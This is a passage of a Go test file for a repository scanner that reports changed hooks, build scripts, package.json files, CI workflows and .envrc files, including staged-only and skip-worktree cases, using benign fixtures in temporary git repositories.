	out, code := runCheckSecrets(t, repo, []string{"--include-ignored"})
	if code != 0 {
		t.Fatalf("scan exit %d: %s", code, out)
	}
	for _, path := range []string{"local/git-actions/pre-commit", "local/native/build.rs", "local/tools/package.json", "app/package.json", "staged/package.json"} {
		if strings.Count(out, path) != 1 {
			t.Errorf("want %s once in %s", path, out)
		}
	}
	for _, path := range []string{"deps/package.json", "local/lib/package.json"} {
		if strings.Contains(out, path) {
			t.Errorf("dependency-only %s in %s", path, out)
		}
	}
}

func TestFullScanReportsStagedInputsEvenWithNoWorkingChange(t *testing.T) {
	pinGitConfig(t)
	t.Run("no files remain", func(t *testing.T) {
		repo, git := gitrepo.New(t)
		git("commit", "--allow-empty", "-qm", "base")
		path := filepath.Join(repo, "package.json")
		if err := os.WriteFile(path, []byte(`{"scripts":{"build":"true"}}`), 0o644); err != nil {
			t.Fatal(err)
		}
		git("add", "package.json")
		if err := os.Remove(path); err != nil {
			t.Fatal(err)
		}
		out, code := runCheckSecrets(t, repo, []string{"--include-ignored"})
		if code != 0 || !strings.Contains(out, "No files to check.") || !strings.Contains(out, "package.json") {
			t.Fatalf("exit %d: %s", code, out)
		}
	})
	t.Run("working file restored to stock", func(t *testing.T) {
		repo, git := gitrepo.New(t)
		if _, err := scaffold.Init(repo, "", nil, []string{"claude"}); err != nil {
			t.Fatal(err)
		}
		rel := ".claude/settings.json"
		file := filepath.Join(repo, rel)
		before, err := os.ReadFile(file)
		if err != nil || !scaffold.Stock(repo, rel) {
			t.Fatalf("stock setup: %v", err)
		}
		git("add", "-f", rel)
		git("commit", "-qm", "base")
		if err := os.WriteFile(file, []byte("{}\n"), 0o644); err != nil {
			t.Fatal(err)
		}
		git("add", rel)
		if err := os.WriteFile(file, before, 0o644); err != nil {
			t.Fatal(err)
		}
		out, code := runCheckSecrets(t, repo, []string{"--include-ignored"})
		if code != 0 || !strings.Contains(out, rel) {
			t.Fatalf("exit %d: %s", code, out)
		}
	})
}

func TestHostSurfacesChangedReadsFlaggedFile(t *testing.T) {
	pinGitConfig(t)
	repo, git := gitrepo.New(t)
	const path = ".github/workflows/job.yml"
	file := filepath.Join(repo, path)
	if err := os.MkdirAll(filepath.Dir(file), 0700); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(file, []byte("name: old\n"), 0600); err != nil {
		t.Fatal(err)
	}
	git("add", path)
	git("commit", "-qm", "workflow")
	git("update-index", "--skip-worktree", path)
	if err := os.WriteFile(file, []byte("name: revision\n"), 0600); err != nil {
		t.Fatal(err)
	}
	if got, _, _ := hostSurfacesChanged(repo, nil); len(got) != 1 || got[0].Path != path {
		t.Fatalf("workflow omitted: %v", got)
	}
}

func TestHostSurfacesKeepLinkedExcludesInsideTheCheckout(t *testing.T) {
	pinGitConfig(t)
	repo, git := gitrepo.New(t)
	if err := os.WriteFile(filepath.Join(repo, "README"), []byte("public\n"), 0600); err != nil {
		t.Fatal(err)
	}
	git("add", "README")
	git("commit", "-qm", "base")
	info := filepath.Join(repo, ".git", "info")
	if err := os.Rename(info, filepath.Join(repo, "metadata")); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink("../metadata", info); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(repo, "metadata", "exclude"), []byte(".envrc\n"), 0600); err != nil {
		t.Fatal(err)
	}
	for _, name := range []string{".envrc", ".githooks/pre-commit"} {
		if err := os.MkdirAll(filepath.Dir(filepath.Join(repo, name)), 0700); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(filepath.Join(repo, name), []byte("fixture\n"), 0600); err != nil {
			t.Fatal(err)
		}
	}
	got, _, err := hostSurfacesChanged(repo, nil)
	if err != nil || len(got) != 1 || got[0].Path != ".githooks/pre-commit" {
		t.Fatalf("checkout exclude was not applied: %+v, %v", got, err)
	}
	if err := os.Remove(info); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink(t.TempDir(), info); err != nil {
		t.Fatal(err)
	}
	if out, code := runCheckSecrets(t, repo, nil); code != 0 || !strings.Contains(out, "Could not review local files") {
		t.Fatalf("no advisory for unreviewable Git input: code=%d %q", code, out)
	}
}
